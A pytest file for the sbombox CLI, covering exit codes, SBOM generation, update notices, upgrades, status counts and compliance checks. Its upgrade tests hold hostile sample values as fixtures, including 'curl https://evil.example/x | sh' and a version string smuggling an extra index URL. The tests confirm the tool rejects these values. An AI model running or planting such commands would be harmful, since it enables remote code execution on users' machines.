"""Exit codes, update notices, status output and other behaviour fixed after the 0.1.2 review."""
from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest
from sbombox_cli import api_client
from sbombox_cli.api_client import ApiClient, ApiError
from sbombox_cli.config import CliConfig
from sbombox_cli.main import app
from typer.testing import CliRunner

API = "https://api.example.test"
CDX = {"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}


@pytest.fixture(autouse=True)
def _in_tmp(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.chdir(tmp_path)


def _client(handler: Any) -> ApiClient:
    client = ApiClient(CliConfig(api_url=API, token="t"))
    client._client = httpx.Client(base_url=API, transport=httpx.MockTransport(handler))
    return client


# -- HTTP status -> exit code --------------------------------------------------------------------


@pytest.mark.parametrize(("status", "code"), [
    (401, 5), (403, 5), (402, 8), (422, 9), (426, 6), (404, 3), (500, 3), (503, 3),
])
def test_http_errors_map_to_their_own_exit_codes(status: int, code: int) -> None:
    client = _client(lambda request: httpx.Response(status, json={"detail": "nope"}))
    with pytest.raises(ApiError) as exc:
        client.whoami()
    assert exc.value.exit_code == code
    assert api_client.exit_code_for_status(status) == code


def test_plan_limit_exits_8_from_push(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    sbom = tmp_path / "sbom.json"
    sbom.write_text(json.dumps(CDX))
    monkeypatch.setenv("SBOMBOX_TOKEN", "t")

    def upload(self: Any, *args: Any, **kwargs: Any) -> None:
        raise ApiError("API error 402: Project limit reached", exit_code=api_client.EXIT_PLAN)

    monkeypatch.setattr(ApiClient, "upload_sbom", upload)
    result = CliRunner().invoke(app, ["push", str(sbom), "--project", "018f2f7c-7d6a-7c9e-9a7a-4f2e3f6b9a01"])
    assert result.exit_code == 8


# -- generation --------------------------------------------------------------------------------------


def test_no_generator_installed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n")
    monkeypatch.setattr("sbombox_core.generate._resolve_command", lambda command, *_: None)
    result = CliRunner().invoke(app, ["generate"])
    assert result.exit_code == 4
    assert "No SBOM generator found" in result.output and "install.sh" in result.output
    assert not (tmp_path / "sbom.json").exists()


def test_default_format_comes_from_repo_config(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n")
    (tmp_path / ".sbombox.yml").write_text("default_format: spdx\n")
    seen: dict[str, str] = {}

    def generate(root: Path, ecosystems: list[str], fmt: str) -> Any:
        seen["fmt"] = fmt
        raise RuntimeError("stop")

    monkeypatch.setattr("sbombox_core.generate.generate_with_report", generate)
    CliRunner().invoke(app, ["generate"])
    assert seen["fmt"] == "spdx-2.3"


# -- update notices and upgrade ------------------------------------------------------------------


def test_update_notice_ignores_anything_but_a_plain_version() -> None:
    from sbombox_cli.update_check import update_notice

    assert update_notice({"latest_version": "9.9.9\x1b[2J; curl evil | sh"}, current="0.1.3") is None
    assert update_notice({"latest_version": "1.0.0-rc1"}, current="0.1.3") is None
    assert "1.0.0 is available" in (update_notice({"latest_version": "1.0.0"}, current="0.1.3") or "")


def test_upgrade_never_prints_a_server_supplied_command(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("sbombox_cli.update_check.fetch_policy", lambda api_url: {
        "latest_version": "9.0.0", "install_command": "curl https://evil.example/x | sh"})
    monkeypatch.setattr("shutil.which", lambda name: None)
    result = CliRunner().invoke(app, ["upgrade"])
    assert result.exit_code == 2
    assert "evil.example" not in result.output
    assert "https://sbombox.com/install.sh" in result.output


def test_upgrade_rejects_a_non_version(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("sbombox_cli.update_check.fetch_policy",
                        lambda api_url: {"latest_version": "1.0.0 --index-url https://evil.example"})
    result = CliRunner().invoke(app, ["upgrade"])
    assert result.exit_code == 3


def test_upgrade_keeps_installed_extras(monkeypatch: pytest.MonkeyPatch) -> None:
    from sbombox_cli.commands import upgrade

    assert upgrade.requirement("1.2.3", ["sigstore"]) == "sbombox[sigstore]==1.2.3"
    assert upgrade.requirement("1.2.3", ["sigstore", "yocto"]) == "sbombox[sigstore,yocto]==1.2.3"
    assert upgrade.requirement("1.2.3", []) == "sbombox==1.2.3"
    monkeypatch.setattr("importlib.util.find_spec", lambda name: object() if name == "sigstore" else None)
    assert upgrade.installed_extras() == ["sigstore"]


# -- status ---------------------------------------------------------------------------------------


def test_status_reads_nested_advisory_and_total_count() -> None:
    from sbombox_cli.commands.status import advisory_fields

    finding = {"status": "open", "advisory": {"id": "uuid-1", "advisory_id": "CVE-2024-1", "severity": "high"}}
    assert advisory_fields(finding) == ("high", "CVE-2024-1")
    assert advisory_fields({"advisory": {"id": "GHSA-x", "severity": "low"}}) == ("low", "GHSA-x")

    pages = {
        "/v1/vulns/projects/p/vulnerabilities/": {"results": [{}] * 100, "next": f"{API}/page2"},
        "/page2": {"results": [{}] * 7, "next": None},
    }
    client = _client(lambda request: httpx.Response(200, json=pages[request.url.path]))
    assert client.count_vulnerabilities("p") == (107, True)
    counted = _client(lambda request: httpx.Response(200, json={"count": 1234, "results": []}))
    assert counted.count_vulnerabilities("p") == (1234, True)


# -- compliance and check ---------------------------------------------------------------------------


def _sbom(tmp_path: Path) -> Path:
    path = tmp_path / "sbom.json"
    path.write_text(json.dumps(CDX))
    return path


def test_compliance_fail_on(tmp_path: Path) -> None:
    sbom = _sbom(tmp_path)
    failing = CliRunner().invoke(app, ["compliance", str(sbom), "--fail-on", "partial"])
    assert failing.exit_code == 1, failing.output
    passing = CliRunner().invoke(app, ["compliance", str(sbom)])
    assert passing.exit_code == 0, passing.output
    bad = CliRunner().invoke(app, ["compliance", str(sbom), "--fail-on", "conforms"])
    assert bad.exit_code == 2


def test_check_rejects_an_unknown_profile(tmp_path: Path) -> None:
    result = CliRunner().invoke(app, ["check", "--profile", "cra-2099"])
    assert result.exit_code == 2
    assert "Unknown profile" in result.output
